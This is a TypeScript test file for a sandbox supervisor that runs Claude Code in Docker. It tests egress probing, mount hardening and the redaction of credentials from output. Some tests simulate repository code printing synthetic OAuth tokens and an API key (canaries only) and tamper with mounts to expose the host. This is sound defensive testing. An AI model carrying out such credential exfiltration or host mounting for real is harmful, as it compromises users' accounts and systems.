describe('the supervisor wiring', () => {
    it('mounts the routes on Hono, reads JSON bodies and bounds their size', async () => {
        const app = new Hono();
        const docker = new FakeDocker();
        const api = mountCodingSandboxes(app, {
            docker,
            env: env(),
            namespace: NS,
            log: () => {},
        });
        await api.runSelfTest();
        const post = (path: string, body: string) =>
            app.request(path, {
                method: 'POST',
                body,
                headers: { 'content-type': 'application/json' },
            });
        expect((await post('/sandboxes', '{not json')).status).toBe(400);
        expect(
            (
                await post(
                    '/sandboxes',
                    JSON.stringify({
                        sessionId: 'x',
                        volumeKey: KEY,
                        pad: 'p'.repeat(600 * 1024),
                    }),
                )
            ).status,
        ).toBe(413);
        const created = await post('/sandboxes', JSON.stringify({ sessionId: 'sess-1', volumeKey: KEY }));
        expect(created.status).toBe(201);
        expect((await app.request('/sandboxes/self-test')).status).toBe(200);
        expect((await app.request('/sandboxes/sess-1/exec/none?wait=1')).status).toBe(404);
    });

    it('patches the pinned supervisor in exactly two places, after its token check', () => {
        const upstream = [
            'import { listenPort } from "./listen-port";',
            'app.use("*", async (context, next) => { /* token check */ });',
            'serve({ port, fetch: app.fetch, idleTimeout: 120 });',
        ].join('\n');
        const patched = hardenSupervisorSandboxes(upstream);
        expect(patched).toContain('import { mountCodingSandboxes } from "./coding-sandbox.mjs";');
        expect(patched.indexOf('mountCodingSandboxes(app')).toBeGreaterThan(patched.indexOf('app.use("*"'));
        expect(patched.indexOf('mountCodingSandboxes(app')).toBeLessThan(patched.indexOf('serve({'));
        expect(() => hardenSupervisorSandboxes('changed upstream')).toThrow(/contract changed/);
        expect(() => hardenSupervisorSandboxes(upstream + upstream)).toThrow(/contract changed/);
    });
});

describe('the egress probe', () => {
    it('reports every name that resolved and every address that answered', async () => {
        const quiet = await runProbe({
            gateway: '10.213.0.1',
            proxy: '10.213.0.2',
            lookup: async () => {
                throw new Error('ENOTFOUND');
            },
            resolveWith: async () => {
                throw new Error('ECONNREFUSED');
            },
            opens: async () => false,
            tunnel: async () => false,
        });
        expect(quiet).toEqual({
            probe: 'socio-egress-probe',
            v: 1,
            resolved: [],
            reached: [],
            tunnel: false,
        });
        expect(probeVerdict(0, `noise\n${JSON.stringify(quiet)}\n`)).toEqual({
            ok: true,
            failures: [],
        });
        const leaky = await runProbe({
            gateway: '10.213.0.1',
            proxy: '10.213.0.2',
            lookup: async (name: string) => (name === 'github.com' ? [{ address: '140.82.112.3' }] : []),
            resolveWith: async (server: string) => (server === '8.8.8.8' ? ['93.184.215.14'] : []),
            opens: async (host: string, port: number) =>
                host === '2606:4700:4700::1111' || (host === '10.213.0.1' && port === 4300),
            tunnel: async () => true,
        });
        expect(leaky.resolved).toEqual(['example.com via 8.8.8.8', 'github.com']);
        expect(leaky.reached).toEqual(['2606:4700:4700::1111:443', 'gateway:4300']);
        expect(probeVerdict(0, JSON.stringify(leaky)).failures).toEqual([
            'resolved example.com via 8.8.8.8',
            'resolved github.com',
            'reached 2606:4700:4700::1111:443',
            'reached gateway:4300',
            'the proxy opened a tunnel',
        ]);
        expect(probeVerdict(0, '{"probe":"socio-egress-probe","resolved":[]}').ok).toBe(false);
    });

    it('reads Docker’s multiplexed logs (stdout only)', () => {
        const frame = (type: number, text: string) => {
            const body = Buffer.from(text);
            const header = Buffer.alloc(8);
            header[0] = type;
            header.writeUInt32BE(body.length, 4);
            return Buffer.concat([header, body]);
        };
        expect(demuxLogs(Buffer.concat([frame(1, 'a'), frame(2, 'err'), frame(1, 'b')]))).toBe('ab');
    });
});

// Keeps the type import used where only values are referenced.
export type { SandboxConfig };

describe('subscription sandboxes (dark)', () => {
    const PROFILE = 'c'.repeat(64);
    const SETTINGS = '/srv/socio/claude/managed-settings.json';
    const on = {
        COMPUTER_RUNTIME: 'runsc',
        CODING_CLAUDE_SUBSCRIPTION: 'on',
        CODING_CLAUDE_MANAGED_SETTINGS: SETTINGS,
    };

    it('stays off unless switched on, with the settings file and gVisor', () => {
        expect(config().subscription).toMatchObject({ enabled: false, reason: 'CODING_CLAUDE_SUBSCRIPTION is off' });
        expect(config(on).subscription).toEqual({
            enabled: true,
            reason: undefined,
            managedSettings: SETTINGS,
            standby: true,
        });
        expect(config({ ...on, CODING_SIGN_IN_STANDBY: 'off' }).subscription).toMatchObject({
            enabled: true,
            standby: false,
        });
        for (const [change, reason] of [
            [{ CODING_CLAUDE_SUBSCRIPTION: 'yes' }, /must be on or off/],
            [{ COMPUTER_RUNTIME: 'runc' }, /COMPUTER_RUNTIME=runsc/],
            [{ COMPUTER_RUNTIME: undefined }, /COMPUTER_RUNTIME=runsc/],
            [{ CODING_CLAUDE_MANAGED_SETTINGS: '' }, /absolute host path/],
            [{ CODING_CLAUDE_MANAGED_SETTINGS: 'settings.json' }, /absolute host path/],
            [{ CODING_CLAUDE_MANAGED_SETTINGS: '/srv/../etc/settings.json' }, /absolute host path/],
            [{ CODING_CLAUDE_MANAGED_SETTINGS: '/srv/claude' }, /absolute host path/],
            [{ CODING_SIGN_IN_STANDBY: 'yes' }, /CODING_SIGN_IN_STANDBY must be on or off/],
        ] as const) {
            const subscription = config({ ...on, ...change }).subscription;
            expect(subscription.enabled, JSON.stringify(change)).toBe(false);
            expect(subscription.reason).toMatch(reason);
        }
        // API-key sandboxes don't depend on it.
        expect(config({ ...on, CODING_CLAUDE_SUBSCRIPTION: 'yes' }).enabled).toBe(true);
    });

    it('refuses a profile key while off, and a malformed one', () => {
        const body = { sessionId: 'sess-1', volumeKey: KEY, profileKey: PROFILE };
        expect(parseCreateRequest(body, config())).toMatchObject({
            ok: false,
            reason: /Subscription sandboxes are off/,
        });
        expect(parseCreateRequest({ ...body, profileKey: 'Alice' }, config(on))).toMatchObject({ ok: false });
        expect(parseCreateRequest(body, config(on))).toMatchObject({ ok: true, value: { profileKey: PROFILE } });
    });

    it("mounts the user's own volumes and the settings file read-only; nothing else from the host", () => {
        const limits = config(on);
        const names = sandboxNames(NS, 'sess-1', KEY, PROFILE);
        const spec = containerSpec(
            limits,
            names,
            { cpus: 1, memoryBytes: 2 * 1024 ** 3, pids: 256 },
            {
                address: '10.213.0.2',
                user: PROXY_USER,
                password: PROXY_PASSWORD,
            },
        );
        expect(spec.HostConfig.Binds).toEqual([]);
        expect(spec.HostConfig.Mounts).toEqual([
            { Type: 'volume', Source: `${NS}-code-work-${KEY}`, Target: '/work', ReadOnly: false },
            {
                Type: 'volume',
                Source: `${NS}-claude-profile-${PROFILE}`,
                Target: '/var/lib/claude/profile',
                ReadOnly: false,
            },
            {
                Type: 'volume',
                Source: `${NS}-claude-capture-${PROFILE}`,
                Target: '/var/lib/claude/capture',
                ReadOnly: false,
            },
            { Type: 'bind', Source: SETTINGS, Target: '/etc/claude-code/managed-settings.json', ReadOnly: true },
        ]);
        expect(spec.HostConfig.Runtime).toBe('runsc');
        expect(spec.HostConfig.Privileged).toBe(false);
        expect(spec.HostConfig.NetworkMode).toBe(`${NS}-code-sess-1`);
        expect(spec.Env).toContain('CLAUDE_CONFIG_DIR=/var/lib/claude/profile');
        expect(spec.Labels[LABELS.profile]).toBe(PROFILE);
        // API-key sandboxes are unchanged: no Claude profile, no host file.
        const plain = containerSpec(
            limits,
            sandboxNames(NS, 'sess-1', KEY),
            { cpus: 1, memoryBytes: 2 * 1024 ** 3, pids: 256 },
            {
                address: '10.213.0.2',
                user: PROXY_USER,
                password: PROXY_PASSWORD,
            },
        );
        expect(plain.HostConfig.Mounts).toHaveLength(1);
        expect(plain.Env.join('\n')).not.toContain('CLAUDE_CONFIG_DIR');
        // A writable settings file, or another host path, is a mismatch.
        const inspected = (change: (mount: DockerJson) => void) => {
            const mounts = spec.HostConfig.Mounts.map((mount: DockerJson) => ({
                Type: mount.Type,
                ...(mount.Type === 'bind' ? { Source: mount.Source } : { Name: mount.Source }),
                Destination: mount.Target,
                RW: !mount.ReadOnly,
            }));
            change(mounts.at(-1));
            return {
                Image: IMAGE_ID,
                Config: { ...spec, Env: spec.Env, ExposedPorts: null },
                HostConfig: {
                    ...structuredClone(spec.HostConfig),
                    MaskedPaths: [...DOCKER_MASKED_PATHS],
                    ReadonlyPaths: [...DOCKER_READONLY_PATHS],
                },
                Mounts: mounts,
                NetworkSettings: { Networks: {} },
            };
        };
        expect(
            specMismatches(
                inspected(() => {}),
                spec,
                IMAGE_ID,
            ),
        ).toEqual([]);
        expect(
            specMismatches(
                inspected((mount) => (mount.RW = true)),
                spec,
                IMAGE_ID,
            ),
        ).toContain('Mounts');
        expect(
            specMismatches(
                inspected((mount) => (mount.Source = '/')),
                spec,
                IMAGE_ID,
            ),
        ).toContain('Mounts');
    });

    it('runs Claude Code on the sign-in, a gateway token for Git only, and no other agent', async () => {
        const { docker, api } = await ready(on);
        expect(
            (await api.handle('POST', '/sandboxes', { sessionId: 'sess-1', volumeKey: KEY, profileKey: PROFILE }))
                .status,
        ).toBe(201);
        // The same session can't come back with another profile.
        expect(
            (
                await api.handle('POST', '/sandboxes', {
                    sessionId: 'sess-1',
                    volumeKey: KEY,
                    profileKey: 'd'.repeat(64),
                })
            ).status,
        ).toBe(409);
        expect(
            (
                await api.handle('POST', '/sandboxes/sess-1/start', {
                    proxyUser: PROXY_USER,
                    proxyPassword: PROXY_PASSWORD,
                })
            ).status,
        ).toBe(200);
        expect(docker.calls).toContain(`createVolume ${NS}-claude-profile-${PROFILE}`);
        expect(docker.calls).toContain(`createVolume ${NS}-claude-capture-${PROFILE}`);
        expect(docker.volumes.get(`${NS}-claude-profile-${PROFILE}`)?.Labels?.[LABELS.profile]).toBe(PROFILE);
        // A fresh workspace: the token (Git only, scoped by the egress proxy)
        // and the clone through the gateway's Git route, as for any sandbox.
        const token = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-t',
            kind: 'token',
            params: { token: `cbgw_${'a'.repeat(43)}` },
            wait: 5,
        });
        expect(token).toMatchObject({ status: 200, body: { state: 'exited', exitCode: 0 } });
        const setup = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-s',
            kind: 'setup',
            params: { repository: 'acme/widgets', base: 'main', branch: 'socio/fix-1', identity: IDENTITY },
            wait: 5,
        });
        expect(setup).toMatchObject({ status: 200, body: { state: 'exited', exitCode: 0 } });
        expect(docker.execs.map((exec) => exec.options.Cmd.join(' '))).toEqual([
            expect.stringContaining('/usr/local/lib/socio/write-token'),
            expect.stringContaining('/usr/local/lib/socio/setup acme/widgets main socio/fix-1'),
        ]);
        docker.execs.length = 0;
        const codex = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-c',
            kind: 'prompt',
            params: promptParams({ harness: 'codex', session: undefined }),
        });
        expect(codex.status).toBe(400);
        const answer = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-1',
            kind: 'prompt',
            params: promptParams({ harness: 'claude-code', session: undefined, model: 'claude-sonnet-4-5' }),
        });
        expect([200, 202]).toContain(answer.status);
        await expect.poll(() => docker.execs.length).toBe(1);
        const [{ options }] = docker.execs;
        expect(options.Cmd).toContain('claude');
        expect(options.Cmd).not.toContain('ANTHROPIC_AUTH_TOKEN');
        expect(options.Cmd.join(' ')).not.toContain('with-token');
        expect(options.Env.join('\n')).not.toMatch(/ANTHROPIC_BASE_URL|gateway\.socio\.internal/);
        // The session host speaks to the gateway's model routes: refused here.
        for (const kind of ['claude-code', 'codex']) {
            const host = await api.handle('POST', '/sandboxes/sess-1/host', { kind });
            expect(host, kind).toMatchObject({
                status: 409,
                body: { error: /not available in subscription sandboxes/ },
            });
        }
        expect(docker.execs).toHaveLength(1);
    });

    it('never returns a credential that repository code prints from the profile volume', async () => {
        // A synthetic sign-in shaped like Claude Code's .credentials.json,
        // and an API key: canaries only, never a real credential.
        const ACCESS = `sk-ant-oat01-${'CanaryAccess_'.repeat(6)}AA`;
        const REFRESH = `sk-ant-ort01-${'CanaryRefresh-'.repeat(6)}BB`;
        const KEY_CANARY = `sk-ant-api03-${'CanaryKey'.repeat(10)}CC`;
        const credentialsFile = JSON.stringify({
            claudeAiOauth: {
                accessToken: ACCESS,
                refreshToken: REFRESH,
                expiresAt: 1_900_000_000_000,
                scopes: ['user:inference'],
                subscriptionType: 'max',
            },
        });
        const { docker, api } = await ready(on);
        await api.handle('POST', '/sandboxes', { sessionId: 'sess-1', volumeKey: KEY, profileKey: PROFILE });
        await api.handle('POST', '/sandboxes/sess-1/start', { proxyUser: PROXY_USER, proxyPassword: PROXY_PASSWORD });
        // A repository test that `cat`s the profile: in Claude's stream-json
        // tool result (JSON-escaped), on stderr, and as plain text.
        docker.onExec = () => ({
            stdout: [
                JSON.stringify({
                    type: 'user',
                    message: { content: [{ type: 'tool_result', content: credentialsFile }] },
                }),
                `key=${KEY_CANARY}`,
                `${ACCESS}${REFRESH}`,
            ].join('\n'),
            stderr: `leak: ${REFRESH} ${KEY_CANARY}`,
            exitCode: 0,
        });
        const answer = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-1',
            kind: 'prompt',
            params: promptParams({ harness: 'claude-code', session: undefined, model: 'claude-sonnet-4-5' }),
            wait: 5,
        });
        expect(answer.status).toBe(200);
        const returned = JSON.stringify(answer.body);
        for (const canary of [ACCESS, REFRESH, KEY_CANARY, 'CanaryAccess', 'CanaryRefresh', 'CanaryKey']) {
            expect(returned).not.toContain(canary);
        }
        // Access and refresh in the tool result, the key, and the two run together (one).
        expect(answer.body.stdout.split('sk-ant-[redacted]')).toHaveLength(5);
        expect(answer.body.stdout).toContain('key=sk-ant-[redacted]');
        expect(answer.body.stderr).toBe('leak: sk-ant-[redacted] sk-ant-[redacted]');
        // The stream-json lines still parse.
        expect(() => JSON.parse(answer.body.stdout.split('\n')[0])).not.toThrow();
        // Collected again later: the same.
        const again = await api.handle('GET', '/sandboxes/sess-1/exec/run-1');
        expect(JSON.stringify(again.body)).not.toContain('Canary');
    });

    it('keeps output bounded while a long credential is redacted', () => {
        // A credential prefix, then a sustained stream of its characters, one
        // write at a time: every write cleans to nothing and nothing is kept.
        const tail = new Tail(64);
        tail.write('start sk-ant-oat01-');
        for (let index = 0; index < 100_000; index++) {
            tail.write('Canary_-');
        }
        expect(tail.chunks.length).toBeLessThanOrEqual(2);
        expect(tail.size).toBeLessThanOrEqual(64);
        tail.write(' end');
        expect(tail.text()).toBe('start sk-ant-[redacted] end');
        expect(tail.chunks.every((chunk) => chunk.length > 0)).toBe(true);
        // Sustained plain output is still capped as before.
        const plain = new Tail(64);
        for (let index = 0; index < 10_000; index++) {
            plain.write('plain output ');
        }
        expect(plain.size).toBe(64);
        expect(plain.truncated).toBe(true);
    });

    it('redacts a credential split across chunks, a byte at a time', () => {
        const secret = `sk-ant-oat01-${'Canary'.repeat(12)}`;
        const text = `before ${secret} middle s sk-an sk-ant after ${secret}`;
        for (const size of [1, 2, 3, 7, 13, text.length]) {
            const redactor = new CredentialRedactor();
            const parts: Buffer[] = [];
            for (let at = 0; at < text.length; at += size) {
                parts.push(redactor.clean(Buffer.from(text.slice(at, at + size))));
            }
            parts.push(redactor.rest());
            expect(Buffer.concat(parts).toString(), `chunks of ${size}`).toBe(
                'before sk-ant-[redacted] middle s sk-an sk-ant after sk-ant-[redacted]',
            );
        }
        // Other bytes pass through unchanged, multi-byte characters included.
        const redactor = new CredentialRedactor();
        const utf8 = Buffer.from('años ✓ s');
        expect(
            Buffer.concat([redactor.clean(utf8.subarray(0, 2)), redactor.clean(utf8.subarray(2)), redactor.rest()]),
        ).toEqual(utf8);
    });
});

describe('Docker 29', () => {
    const PROFILE = 'c'.repeat(64);
    const SETTINGS = '/srv/socio/claude/managed-settings.json';
    const on = {
        COMPUTER_RUNTIME: 'runsc',
        CODING_CLAUDE_SUBSCRIPTION: 'on',
        CODING_CLAUDE_MANAGED_SETTINGS: SETTINGS,
    };

    it('accepts mounts inspected without ReadOnly: false, and still refuses any other difference', () => {
        const spec = containerSpec(
            config(on),
            sandboxNames(NS, 'sess-1', KEY, PROFILE),
            { cpus: 1, memoryBytes: 2 * 1024 ** 3, pids: 256 },
            { address: '10.213.0.2', user: PROXY_USER, password: PROXY_PASSWORD },
        );
        // What Docker 29 reports: `"ReadOnly": false` left out, `true` kept.
        const reported = () =>
            spec.HostConfig.Mounts.map(({ ReadOnly, ...mount }: DockerJson) =>
                ReadOnly ? { ...mount, ReadOnly } : mount,
            );
        const inspected = (change: (mounts: DockerJson[]) => void = () => {}) => {
            const mounts = reported();
            change(mounts);
            return {
                Image: IMAGE_ID,
                Config: { ...spec, Env: spec.Env, ExposedPorts: null },
                HostConfig: {
                    ...structuredClone(spec.HostConfig),
                    Mounts: mounts,
                    MaskedPaths: [...DOCKER_MASKED_PATHS],
                    ReadonlyPaths: [...DOCKER_READONLY_PATHS],
                },
                Mounts: spec.HostConfig.Mounts.map((mount: DockerJson) => ({
                    Type: mount.Type,
                    ...(mount.Type === 'bind' ? { Source: mount.Source } : { Name: mount.Source }),
                    Destination: mount.Target,
                    RW: !mount.ReadOnly,
                })),
                NetworkSettings: { Networks: {} },
            };
        };
        expect(reported().filter((mount: DockerJson) => 'ReadOnly' in mount)).toHaveLength(1);
        expect(specMismatches(inspected(), spec, IMAGE_ID)).toEqual([]);
        for (const change of [
            // The settings file, writable.
            (mounts: DockerJson[]) => delete mounts.at(-1).ReadOnly,
            (mounts: DockerJson[]) => (mounts.at(-1).ReadOnly = false),
            // The workspace, read-only, or another value for the flag.
            (mounts: DockerJson[]) => (mounts[0].ReadOnly = true),
            (mounts: DockerJson[]) => (mounts[0].ReadOnly = 'false'),
            // Another source, target or mount.
            (mounts: DockerJson[]) => (mounts[0].Source = 'other-volume'),
            (mounts: DockerJson[]) => (mounts[0].Target = '/'),
            (mounts: DockerJson[]) => mounts.push({ Type: 'bind', Source: '/', Target: '/host' }),
            (mounts: DockerJson[]) => mounts.pop(),
        ]) {
            expect(specMismatches(inspected(change), spec, IMAGE_ID), String(change)).toContain('HostConfig.Mounts');
        }
    });

    it('reserves the gateway address, so the proxy never takes it', () => {
        const names = sandboxNames(NS, 'sess-1', KEY);
        const spec = networkSpec(config(), names, '10.213.0.16/28', { cpus: 1, memoryBytes: 1, pids: 64 });
        expect(spec.IPAM.Config).toEqual([{ Subnet: '10.213.0.16/28', Gateway: '10.213.0.17' }]);
        expect(
            networkSpec(config(), names, '10.219.0.240/28', { cpus: 1, memoryBytes: 1, pids: 64 }).IPAM.Config,
        ).toEqual([{ Subnet: '10.219.0.240/28', Gateway: '10.219.0.241' }]);
        const inspected = (gateway?: string) => ({
            Name: spec.Name,
            Driver: 'bridge',
            Internal: true,
            EnableIPv6: false,
            Attachable: false,
            IPAM: { Config: [{ Subnet: '10.213.0.16/28', ...(gateway ? { Gateway: gateway } : {}) }] },
            Labels: spec.Labels,
            Options: spec.Options,
            Containers: { proxy: { IPv4Address: '10.213.0.18/28' } },
        });
        expect(networkMismatches(inspected('10.213.0.17'), spec, ['proxy'])).toEqual([]);
        expect(networkMismatches(inspected(), spec, ['proxy'])).toContain('IPAM.Gateway');
        expect(networkMismatches(inspected('10.213.0.18'), spec, ['proxy'])).toContain('IPAM.Gateway');
    });

    it('runs subscription Claude Code without web tools, as the gateway route does', () => {
        const plan = execPlan(
            'prompt',
            { harness: 'claude-code', model: 'claude-sonnet-4-5', prompt: 'Hi', identity: IDENTITY },
            config(on),
            true,
        );
        expect(plan.ok).toBe(true);
        const argv = plan.ok ? plan.value.argv : [];
        const at = argv.indexOf('--disallowedTools');
        expect(at).toBeGreaterThan(0);
        expect(argv.slice(at + 1, at + 3)).toEqual(['WebFetch', 'WebSearch']);
    });

    it('hands a command exactly its stdin bytes, then the end of file, through a fixed script', () => {
        expect(withStdinOfLength(['timeout', '60s', 'claude', '-p'], 12)).toEqual([
            'sh',
            '-c',
            'head -c "$0" | "$@"',
            '12',
            'timeout',
            '60s',
            'claude',
            '-p',
        ]);
        // The script itself, under a real shell: the bytes, EOF, the command's exit status.
        const script = withStdinOfLength(['sh', '-c', 'cat; echo; exit 7'], 5);
        let status = 0;
        let output = '';
        try {
            output = execFileSync(script[0], script.slice(1), { input: 'helloEXTRA' }).toString();
        } catch (error) {
            status = (error as { status: number }).status;
            output = String((error as { stdout: Buffer }).stdout);
        }
        expect({ status, output }).toEqual({ status: 7, output: 'hello\n' });
    });

    it('sends prompts on stdin without ending the stream', async () => {
        const { docker, api } = await started();
        const answer = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-1',
            kind: 'prompt',
            params: promptParams({ prompt: 'Añade los tests.' }),
            wait: 5,
        });
        expect(answer.body.state).toBe('exited');
        const [{ options, stdin }] = docker.execs;
        expect(options.Cmd.slice(0, 4)).toEqual(['sh', '-c', 'head -c "$0" | "$@"', String(Buffer.byteLength(stdin))]);
        expect(stdin).toBe('Añade los tests.');
    });

    describe('exec start over the socket', () => {
        let dir: string;
        let server: Server;
        const listen = async (onRequest: (socket: Socket, request: string) => void) => {
            dir = mkdtempSync(join(tmpdir(), 'socio-exec-'));
            const path = join(dir, 'docker.sock');
            server = createServer((socket) => {
                let request = '';
                socket.on('data', (chunk) => {
                    request += chunk.toString('latin1');
                    if (request.includes('\r\n\r\n{') && request.endsWith('}')) {
                        onRequest(socket, request);
                    }
                });
            });
            await new Promise<void>((resolve) => server.listen(path, resolve));
            return path;
        };
        const close = async () => {
            await new Promise((resolve) => server.close(resolve));
            rmSync(dir, { recursive: true, force: true });
        };
        const frame = (type: number, text: string) => {
            const body = Buffer.from(text);
            const header = Buffer.alloc(8);
            header[0] = type;
            header.writeUInt32BE(body.length, 4);
            return Buffer.concat([header, body]);
        };
        const demux = (stream: DockerJson, out: PassThrough, err: PassThrough) => {
            // docker-modem's demuxStream, reduced to whole frames.
            let buffer = Buffer.alloc(0);
            stream.on('data', (chunk: Buffer) => {
                buffer = Buffer.concat([buffer, chunk]);
                while (buffer.length >= 8 && buffer.length >= 8 + buffer.readUInt32BE(4)) {
                    const size = buffer.readUInt32BE(4);
                    (buffer[0] === 2 ? err : out).write(buffer.subarray(8, 8 + size));
                    buffer = buffer.subarray(8 + size);
                }
            });
        };

        it('upgrades by hand and keeps output that arrives with the headers', async () => {
            let seen = '';
            const path = await listen((socket, request) => {
                seen = request;
                socket.write(
                    Buffer.concat([
                        Buffer.from(
                            'HTTP/1.1 101 UPGRADED\r\nContent-Type: application/vnd.docker.multiplexed-stream\r\nConnection: Upgrade\r\nUpgrade: tcp\r\n\r\n',
                        ),
                        frame(1, 'out\n'),
                    ]),
                );
                socket.once('data', (chunk) => {
                    socket.write(frame(2, `got ${chunk.toString()}`));
                    socket.end();
                });
            });
            try {
                const stream = await attachExec({ socketPath: path, execId: 'exec-1', version: '1.47' });
                const out = new PassThrough();
                const err = new PassThrough();
                let stdout = '';
                let stderr = '';
                out.on('data', (chunk) => (stdout += chunk));
                err.on('data', (chunk) => (stderr += chunk));
                demux(stream, out, err);
                const ended = new Promise((resolve) => stream.on('end', resolve));
                stream.resume();
                stream.write('stdin');
                await ended;
                expect(seen).toMatch(/^POST \/v1\.47\/exec\/exec-1\/start HTTP\/1\.1\r\n/);
                expect(seen).toMatch(/\r\nUpgrade: tcp\r\n/);
                expect(seen.endsWith('{"Detach":false,"Tty":false}')).toBe(true);
                expect({ stdout, stderr }).toEqual({ stdout: 'out\n', stderr: 'got stdin' });
            } finally {
                await close();
            }
        });

        it("starts the API's execs this way when the client names its socket, as dockerode does", async () => {
            const path = await listen((socket, request) => {
                expect(request).toMatch(/^POST \/exec\/exec-1\/start /);
                socket.write('HTTP/1.1 101 UPGRADED\r\nConnection: Upgrade\r\nUpgrade: tcp\r\n\r\n');
                socket.write(frame(1, '## main\n'));
                socket.end();
            });
            try {
                const { docker, api } = await started();
                // dockerode's default: a function that finds the socket.
                Object.assign(docker.modem, {
                    getSocketPath: async () => path,
                    demuxStream: (stream: DockerJson, out: DockerJson, err: DockerJson) => demux(stream, out, err),
                });
                const container = docker.getContainer.bind(docker);
                docker.getContainer = (name: string) => {
                    const found = container(name);
                    return {
                        ...found,
                        exec: async () => ({
                            id: 'exec-1',
                            start: () => Promise.reject(new Error('(HTTP code 101) unexpected')),
                            inspect: async () => ({ Running: false, ExitCode: 0 }),
                        }),
                    };
                };
                const answer = await api.handle('POST', '/sandboxes/sess-1/exec', {
                    runId: 'run-1',
                    kind: 'status',
                    wait: 5,
                });
                expect(answer).toMatchObject({
                    status: 200,
                    body: { state: 'exited', exitCode: 0, stdout: '## main\n' },
                });
            } finally {
                await close();
            }
        });

        it("rejects Docker's error answers with their status", async () => {
            const path = await listen((socket) => {
                const body = '{"message":"No such exec instance: exec-1"}';
                socket.write(
                    `HTTP/1.1 404 Not Found\r\nContent-Type: application/json\r\nContent-Length: ${body.length}\r\n\r\n${body}`,
                );
            });
            try {
                await expect(attachExec({ socketPath: path, execId: 'exec-1' })).rejects.toMatchObject({
                    statusCode: 404,
                    message: '(HTTP code 404) No such exec instance: exec-1',
                });
            } finally {
                await close();
            }
        });

        it('gives up on a start that never answers', async () => {
            const sockets: Socket[] = [];
            const path = await listen((socket) => sockets.push(socket));
            try {
                await expect(attachExec({ socketPath: path, execId: 'exec-1', timeoutMs: 50 })).rejects.toMatchObject({
                    timedOut: true,
                });
            } finally {
                for (const socket of sockets) {
                    socket.destroy();
                }
                await close();
            }
        });
    });

    it("fails an exec, and frees the session's lock, when its start never answers", async () => {
        const docker = new FakeDocker();
        const api = createSandboxApi({ docker, config: config(), log: () => {}, execStartMs: 50 });
        expect((await api.handle('POST', '/sandboxes', { sessionId: 'sess-1', volumeKey: KEY })).status).toBe(201);
        expect(
            (
                await api.handle('POST', '/sandboxes/sess-1/start', {
                    proxyUser: PROXY_USER,
                    proxyPassword: PROXY_PASSWORD,
                })
            ).status,
        ).toBe(200);
        const container = docker.getContainer.bind(docker);
        docker.getContainer = (name: string) => {
            const found = container(name);
            return {
                ...found,
                exec: async (options: DockerJson) => ({
                    ...(await found.exec(options)),
                    start: () => new Promise(() => {}),
                }),
            };
        };
        const prompt = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-1',
            kind: 'prompt',
            params: promptParams(),
        });
        expect(prompt.status).toBe(504);
        expect((await api.handle('GET', '/sandboxes/sess-1/exec/run-1')).body.state).toBe('failed');
        expect((await api.handle('POST', '/sandboxes/sess-1/host', { kind: 'codex' })).status).toBe(504);
        // Neither holds the session: it is deleted at once.
        expect((await api.handle('DELETE', '/sandboxes/sess-1')).status).toBe(200);
    });
});

describe('web sign-in (docs/CODING-CLAUDE-ACCOUNTS.md)', () => {
    const PROFILE = 'c'.repeat(64);
    const SETTINGS = '/srv/socio/claude/managed-settings.json';
    const on = {
        COMPUTER_RUNTIME: 'runsc',
        CODING_CLAUDE_SUBSCRIPTION: 'on',
        CODING_CLAUDE_MANAGED_SETTINGS: SETTINGS,
    };
    const URL_SHOWN =
        'https://claude.com/cai/oauth/authorize?code=true&client_id=test&response_type=code&redirect_uri=https%3A%2F%2Fplatform.claude.com%2Foauth%2Fcode%2Fcallback&state=abc';
    const RIGHT = 'right-code-0123#state-abc';
    const credential = (claims: Record<string, unknown>) => ({
        proxyUser: Buffer.from(JSON.stringify(claims)).toString('base64url'),
        proxyPassword: PROXY_PASSWORD,
    });
    const closed = (id: string) => credential({ s: id, a: [], n: '10.213.0.0/28', e: 1, t: [] });

    /**
     * A fake Docker whose `claude auth login` behaves as Claude Code 2.1.309
     * does without a terminal: it prints the URL, waits on stdin, and on a
     * line signs in (the right code) or fails (any other); `claude auth
     * status` reports the profile it wrote.
     */
    function signInDocker(
        change: Record<string, string> = {},
        signInMs?: number,
        extra: { selfTestWaitMs?: number; now?: () => number } = {},
    ) {
        const docker = new FakeDocker();
        const logs: string[] = [];
        const written: string[] = [];
        let signedIn = false;
        const getContainer = docker.getContainer.bind(docker);
        docker.getContainer = (name: string) => {
            const container = getContainer(name);
            const exec = container.exec;
            return {
                ...container,
                exec: async (options: DockerJson) => {
                    if (options.Cmd.join(' ') !== SIGN_IN_ARGV.join(' ')) {
                        return exec(options);
                    }
                    docker.execs.push({ options, stdin: '' });
                    const stream: DockerJson = new EventEmitter();
                    let exitCode = -1;
                    stream.destroy = () => stream.emit('close');
                    stream.write = (chunk: string) => {
                        written.push(chunk);
                        setImmediate(() => {
                            if (chunk === `${RIGHT}\n`) {
                                signedIn = true;
                                stream.out.write(Buffer.from('Login successful.\n'));
                                exitCode = 0;
                            } else {
                                // The error carries a credential shape too: it never comes back.
                                stream.out.write(
                                    Buffer.from(`Login failed: invalid_grant sk-ant-oat01-${'Q'.repeat(40)}\n`),
                                );
                                exitCode = 1;
                            }
                            stream.emit('end');
                        });
                        return true;
                    };
                    return {
                        start: async () => {
                            setImmediate(() => {
                                stream.out.write(Buffer.from('Opening browser to sign in…\n'));
                                stream.out.write(Buffer.from(`If the browser didn't open, visit: ${URL_SHOWN}\n`));
                                stream.out.write(Buffer.from('Paste code here if prompted > '));
                            });
                            return stream;
                        },
                        inspect: async () => ({ ExitCode: exitCode }),
                    };
                },
            };
        };
        docker.onExec = (options) =>
            options.Cmd.join(' ') === 'claude auth status --json'
                ? {
                      stdout: JSON.stringify({
                          loggedIn: signedIn,
                          authMethod: signedIn ? 'claude.ai' : 'none',
                          ...(signedIn
                              ? { email: 'ada@example.com', orgId: 'org-1', orgName: 'Ada', subscriptionType: 'max' }
                              : {}),
                      }),
                      exitCode: signedIn ? 0 : 1,
                  }
                : { stdout: 'ok', exitCode: 0 };
        const api = createSandboxApi({
            docker,
            config: config({ ...on, ...change }),
            log: (line) => logs.push(line),
            ...(signInMs ? { signInMs } : {}),
            ...extra,
        });
        return { docker, api, logs, written };
    }

    /**
     * What sign-ins left in Docker: containers, networks and volumes named
     * for a sign-in, except the standby's (once made). Profile volumes stay.
     */
